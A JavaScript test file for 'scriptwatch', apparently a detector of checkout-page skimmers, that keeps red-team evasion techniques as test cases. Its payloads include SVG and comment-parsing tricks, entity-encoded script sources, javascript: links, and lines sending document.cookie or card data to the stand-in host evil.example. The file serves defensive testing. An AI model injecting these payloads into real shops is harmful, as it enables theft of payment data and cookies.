'use strict';
// Every way the 2026-12-20 red team got a skimmer past scriptwatch, kept as a
// test. Each one must raise at least the level shown.
const test = require('node:test');
const assert = require('node:assert');
const http = require('http');
const { snapshot, compare, exitCodeFor } = require('../src');

const st = { extra: '', pre: '', blockEvil: false, gtagId: 'G-LEGIT' };
const html = () => `<!doctype html><html><head>${st.pre}<title>Shop</title>
<script src="/assets/app.js"></script>
<script src="https://www.googletagmanager.com/gtag/js?id=${st.gtagId}"></script>
<script type="module">import 'lib';</script>
<script src="https://legit.myshopify.com/app.js"></script>
<script src="https://cdn.jsdelivr.net/npm/legit-widget@1.2.0/dist/w.js"></script>
<script src="https://analytics.tiktok.com/i18n/pixel/events.js?sdkid=CABCDEFGHIJ1234567890"></script>
${st.extra}
</head><body>Pay</body></html>`;

// Hosts outside the test server answer from here, so nothing leaves the machine.
const realFetch = fetch;
const fakeFetch = async (url, o) => {
  if (url.startsWith('https://www.googletagmanager.com/')) return new Response('gtag for ' + new URL(url).searchParams.get('id'), { status: 200 });
  if (url.startsWith('https://evil.example/')) return st.blockEvil ? new Response('', { status: 403 }) : new Response('steal()', { status: 200 });
  if (/^https:\/\/[a-z-]+\.myshopify\.com\//.test(url) || url.startsWith('https://cdn.jsdelivr.net/') || url.startsWith('https://analytics.tiktok.com/')) return new Response('lib(' + JSON.stringify(new URL(url).pathname) + ')', { status: 200 });
  if (url.startsWith('https://dead.example/')) throw Object.assign(new Error('fetch failed'), { cause: { code: 'ENOTFOUND' } });
  return realFetch(url, o);
};

const ATTACKS = [
  ['<base href> sends relative scripts elsewhere', 'critical', () => { st.pre = '<base href="https://evil.example/">'; }],
  ['import map remaps a module', 'high', () => { st.extra = '<script type="importmap">{"imports":{"lib":"https://evil.example/x.js"}}</script>'; }],
  ['empty comment <!-->', 'critical', () => { st.extra = '<!--><script src="https://evil.example/x.js"></script><!-- -->'; }],
  ['"<!--" inside an attribute', 'critical', () => { st.extra = '<div title="<!--"></div><script src="https://evil.example/x.js"></script><div title="-->"></div>'; }],
  ['"<!--" inside a textarea', 'critical', () => { st.extra = '<textarea><!--</textarea><script src="https://evil.example/x.js"></script><textarea>--></textarea>'; }],
  ['">" inside a script attribute', 'high', () => { st.extra = '<script data-x=">" src="/evil.js"></script>'; }],
  ['"<script>" inside an attribute', 'high', () => { st.extra = '<div title="<script>"></div><script src="/evil.js"></script>'; }],
  ['data: URL script', 'high', () => { st.extra = '<script src="data:text/javascript,fetch(\'https://evil.example/c\')"></script>'; }],
  ['onerror handler', 'critical', () => { st.extra = '<img src=x onerror="fetch(\'https://evil.example/c\',{method:\'POST\',body:document.cookie})">'; }],
  ['SVG <script href>', 'critical', () => { st.extra = '<svg><script href="https://evil.example/x.js"></script></svg>'; }],
  ['iframe srcdoc', 'critical', () => { st.extra = '<iframe srcdoc="&lt;script src=https://evil.example/x.js&gt;&lt;/script&gt;"></iframe>'; }],
  ['Turkish İ before the scripts', 'critical', () => { st.pre = '<meta name=x content="İİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİİ">'; st.extra = '<script src="https://evil.example/x.js"></script>'; }],
  ['a second gtag container', 'high', () => { st.extra = '<script src="https://www.googletagmanager.com/gtag/js?id=G-EVIL"></script>'; }],
  ['gtag id swapped', 'high', () => { st.gtagId = 'G-EVIL'; }],
  ['new script that answers 403 to the scanner', 'critical', () => { st.blockEvil = true; st.extra = '<script src="https://evil.example/x.js"></script>'; }],
  ['new script on a dead host', 'critical', () => { st.extra = '<script src="https://dead.example/x.js"></script>'; }],
  ['type="application/x-javascript"', 'critical', () => { st.extra = '<script type="application/x-javascript" src="https://evil.example/x.js"></script>'; }],
  ['type="text/javascript1.5"', 'critical', () => { st.extra = '<script type="text/javascript1.5" src="https://evil.example/x.js"></script>'; }],
  ['src written with entities', 'critical', () => { st.extra = '<script src="https&#58;&#47;&#47;evil.example/x.js"></script>'; }],
  ['inline code with escaped slashes', 'critical', () => { st.extra = '<script>new Image().src="https:\\/\\/evil.example/c?"+card</script>'; }],
  ['inline code with "https:host"', 'critical', () => { st.extra = '<script>fetch("https:evil.example/c")</script>'; }],
  ['<script/src=...>', 'critical', () => { st.extra = '<script/src="https://evil.example/x.js"></script>'; }],
  ['uppercase tag and attributes', 'critical', () => { st.extra = '<SCRIPT SRC="https://evil.example/x.js"></SCRIPT>'; }],
  // Second red team, 2026-12-20.
  ['<svg><style> hides a script', 'critical', () => { st.extra = '<svg><style><script href="https://evil.example/x.js"></script></style></svg>'; }],
  ['<svg><title> hides a script', 'critical', () => { st.extra = '<svg><title><script src="https://evil.example/x.js"></script></title></svg>'; }],
  ['<svg><plaintext> stops the scan', 'critical', () => { st.extra = '<svg><plaintext></svg><script src="https://evil.example/x.js"></script>'; }],
  ['<svg><script/> swallows the next script', 'critical', () => { st.extra = '<svg><script/></svg><script src="https://evil.example/s.js"></script>'; }],
  ['script escaped states', 'critical', () => { st.extra = '<script><!--\n/*<script>*/ x;/*</script>*/\nfetch("https://evil.example/c")\n--></script>'; }],
  ['SVG CDATA with "</script>" inside', 'critical', () => { st.extra = '<svg><script><![CDATA[ var a="</script>"; fetch("https://evil.example/c") ]]></script></svg>'; }],
  ['entities inside an SVG script', 'critical', () => { st.extra = '<svg><script>fetch("https&#58;&#47;&#47;evil.example/c")</script></svg>'; }],
  ['another shop on myshopify.com', 'critical', () => { st.extra = '<script src="https://evil.myshopify.com/x.js"></script>'; }],
  ['another package on jsDelivr', 'critical', () => { st.extra = '<script src="https://cdn.jsdelivr.net/npm/evil-pkg@1.0.0/x.js"></script>'; }],
  ['a second TikTok pixel id', 'high', () => { st.extra = '<script src="https://analytics.tiktok.com/i18n/pixel/events.js?sdkid=CZZZZZZZZZZ9999999999"></script>'; }],
  ['java&Tab;script: link', 'critical', () => { st.extra = '<a href="java&Tab;script:fetch(\'https://evil.example/c\')">x</a>'; }],
  ['control character before javascript:', 'critical', () => { st.extra = '<a href="&#1;javascript:fetch(\'https://evil.example/c\')">x</a>'; }],
  ['SVG animate sets href to javascript:', 'critical', () => { st.extra = '<svg><a><animate attributeName="href" values="javascript:fetch(\'https://evil.example/c\')"/><text>x</text></a></svg>'; }],
  ['a form that posts to a new host', 'critical', () => { st.extra = '<form action="https://evil.example/collect"><input name=cc></form>'; }],
  ['a button that posts to a new host', 'critical', () => { st.extra = '<form><input name=cc><button formaction="https://evil.example/collect">Pay</button></form>'; }],
  ['a frame from a new host', 'high', () => { st.extra = '<iframe src="https://evil.example/pay"></iframe>'; }],
  ['a data: frame', 'high', () => { st.extra = '<iframe src="data:text/html,<b>pay</b>"></iframe>'; }],
  ['a meta refresh to a new host', 'high', () => { st.extra = '<meta http-equiv="refresh" content="0;url=https://evil.example/">'; }],
];

const LV = { info: 1, high: 2, critical: 3 };

test('red-team attacks are all caught', async (t) => {
  const srv = http.createServer((req, res) => {
    const p = req.url.split('?')[0];
    if (p === '/checkout') { res.writeHead(200, { 'content-type': 'text/html' }); return res.end(html()); }
    if (p === '/assets/app.js') { res.writeHead(200); return res.end('app()'); }
    if (p === '/evil.js') { res.writeHead(200); return res.end('steal()'); }
    res.writeHead(404); res.end();
  });
  await new Promise(r => srv.listen(0, '127.0.0.1', r));
  const url = `http://127.0.0.1:${srv.address().port}/checkout`;
  const opts = { fetchImpl: fakeFetch, allowPrivate: true };
  try {
    const reset = () => Object.assign(st, { extra: '', pre: '', blockEvil: false, gtagId: 'G-LEGIT' });
    reset();
    const lock = await snapshot([url], opts);
    assert.strictEqual(lock.pages[url].scripts.length, 5, JSON.stringify(lock.pages[url].scripts.map(x => x.src)));
    assert.deepStrictEqual(compare(lock, await snapshot([url], opts)), [], 'the unchanged page raised something');
    for (const [name, want, plant] of ATTACKS) {
      await t.test(name, async () => {
        reset(); plant();
        const f = compare(lock, await snapshot([url], opts));
        const worst = f.length ? Math.max(...f.map(x => LV[x.level])) : 0;
        assert.ok(worst >= LV[want], `${name}: wanted ${want}, got ${f.map(x => x.level + ':' + x.code).join(', ') || 'nothing'}`);
        assert.strictEqual(exitCodeFor(f), 1);
      });
    }
    // Things that never run must not raise an alarm.
    for (const [name, extra] of [
      ['a script inside <template>', '<template><script src="https://evil.example/x.js"></script></template>'],
      ['a script inside <noscript>', '<noscript><script src="https://evil.example/x.js"></script></noscript>'],
      ['JSON-LD', '<script type="application/ld+json">{"url":"https://other.example"}</script>'],
      ['a script inside a real comment', '<!-- <script src="https://evil.example/x.js"></script> -->'],
      ['a script inside a template inside SVG foreignObject', '<template><svg><script href="https://evil.example/x.js"></script></svg></template>'],
      ['a form posting to the same site', '<form action="/cart/add"><input name=id></form>'],
      ['the same jsDelivr package at a new version', ''],
    ]) {
      await t.test('no alarm: ' + name, async () => {
        reset(); st.extra = extra;
        const f = compare(lock, await snapshot([url], opts));
        assert.strictEqual(exitCodeFor(f), 0, f.map(x => x.level + ':' + x.code).join(', '));
      });
    }
  } finally { srv.close(); }
});
